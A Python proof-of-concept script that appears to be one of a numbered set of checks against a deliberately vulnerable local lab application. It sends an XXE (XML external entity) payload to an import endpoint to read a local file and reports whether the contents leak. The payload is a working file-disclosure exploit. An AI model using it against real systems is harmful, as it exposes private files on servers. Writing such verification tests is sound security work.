"""PoC V04 - XXE (CWE-611). Exfiltrate a local file via external entity."""
import os
import sys
from pathlib import Path

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")
REPO = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TARGET = os.path.join(REPO, "secret_internal.txt")
# as_uri() yields file:///C:/... on Windows; "file://" + a backslash path is rejected by libxml2.
TARGET_URI = Path(TARGET).as_uri()


def run(base: str = BASE) -> bool:
    xml = f"""<?xml version="1.0"?>
<!DOCTYPE data [ <!ENTITY xxe SYSTEM "{TARGET_URI}"> ]>
<data>&xxe;</data>"""
    print(f"[V04] POST /api/import with external entity -> {TARGET_URI}")
    r = requests.post(f"{base}/api/import", data=xml,
                      headers={"Content-Type": "application/xml"}, timeout=5)
    data = r.json()
    parsed = data.get("parsed", "")
    print(f"[V04] disclosed file content:\n{parsed}")
    ok = "INTERNAL_FILE_DISCLOSED" in parsed
    print(f"[V04] RESULT: {'VULNERABLE - local file exfiltrated' if ok else 'blocked: ' + str(data)}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
